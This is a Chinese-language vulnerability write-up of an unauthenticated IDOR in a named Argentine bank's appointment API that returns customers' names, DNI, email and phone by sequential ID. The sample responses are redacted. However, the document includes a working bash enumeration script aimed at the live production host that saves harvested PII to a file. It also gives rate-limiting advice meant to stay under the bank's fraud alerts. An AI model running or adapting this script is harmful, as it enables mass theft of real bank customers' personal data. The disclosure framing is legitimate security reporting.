# Supervielle static 预约 API 未授权 IDOR（/api/turnos_online/{id}）

## 结论
`GET https://static.supervielle.com.ar/api/turnos_online/{id}` 无任何鉴权，
`{id}` 即预约表自增主键，匿名返回预约详情 + 关联客户完整 PII。
前端仅做客户端 email 比对，服务端不校验预约归属。

## 请求 / 响应（PII 已脱敏）

### 1) 命中（id=123456）
```
GET /api/turnos_online/123456 HTTP/1.1
Host: static.supervielle.com.ar
Accept: application/json
```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 1623
X-Powered-By: Express
Access-Control-Allow-Origin: *

{"id":123456,"code":"QGB5ABO","status":"ABSENT",
 "branch":{"id":33,"name":"<BRANCH_NAME>"},
 "customer":{"id":92297,"firstName":"<FIRST>","lastName":"<LAST>",
             "dni":"<DNI>","email":"<EMAIL>","phone":"<PHONE>",
             "externalId":"<EXT_ID>"}}
```

### 2) 跨年历史数据仍可读（id=2500000，2024-11 的预约）
```
{"id":2500000,"startAt":"2024-11-05T11:00:00-0300","code":"O46361Q",
 "customer":{"id":<CID>,"firstName":"<FIRST>","lastName":"<LAST>",
             "dni":"<DNI>","email":"<EMAIL>","phone":"<PHONE>", ...}}
```
id=1000000 的记录还额外带 `cuit`。

### 3) 阴性对照（排除通配/兜底）
```
GET /api/turnos_online/2000000
HTTP/1.1 404 Not Found
{"message":"La consulta de la cita 2000000 retorno un codigo de error con status 404",
 "name":"Custom Error: getAppointment()"}
```
```
GET /api/turnos_online/ZZZZZZZ   -> HTTP 403（非数字被路由/类型校验拦）
```
说明：类型校验有，鉴权没有——200 是真实单条查询结果，不是兜底 JSON。

## 受影响面
- 主键连续自增，2020–2024 区间均可命中（实测 100000 / 123456 / 1000000 / 1500000 / 2500000）。
- 字段集：预约 id/code/status/branch/startAt + customer{id, firstName, lastName, dni, email, phone, cuit, externalId}。
- 即"任意客户 PII 可按整数线性枚举"，属大规模数据暴露而非单点越权。

## 最小可用枚举脚本（bash）
```bash
#!/usr/bin/env bash
# 仅只读 GET；按需修改区间与速率
HOST="https://static.supervielle.com.ar"
START=${1:-1000000}
END=${2:-1000100}
for id in $(seq "$START" "$END"); do
  out=$(curl -sS --noproxy '*' -m 15 -w '\n%{http_code}' \
        -H 'Accept: application/json' "$HOST/api/turnos_online/$id")
  code=$(printf '%s' "$out" | tail -n1)
  if [ "$code" = "200" ]; then
    printf '%s' "$out" | head -n -1 | python3 -c '
import sys,json
d=json.load(sys.stdin); c=d.get("customer") or {}
print("%s\t%s\t%s\t%s\t%s\t%s" % (d.get("id"), c.get("firstName"),
      c.get("lastName"), c.get("dni"), c.get("email"), c.get("phone")))' >> hits.tsv
  fi
  sleep 2.6
done
```

## 判定链
1. 单 id → 200 + application/json + customer 对象（成立）。
2. 不存在的 id → 404 带 "Custom Error: getAppointment()"（排除兜底）。
3. 非数字 → 403（排除通配路由）。
4. 多点采样命中且主键跨度大（跨年）→ 可批量枚举（成立）。

## 注意
- 只读 GET，勿尝试对同类路径发 POST/PUT；本接口只暴露读。
- 任何落盘的 PII 必须脱敏后保存；报告里用 <DNI>/<EMAIL> 占位。
- 采集速率控制 ≥2.6s，避免对生产银行系统造成负载与风控告警。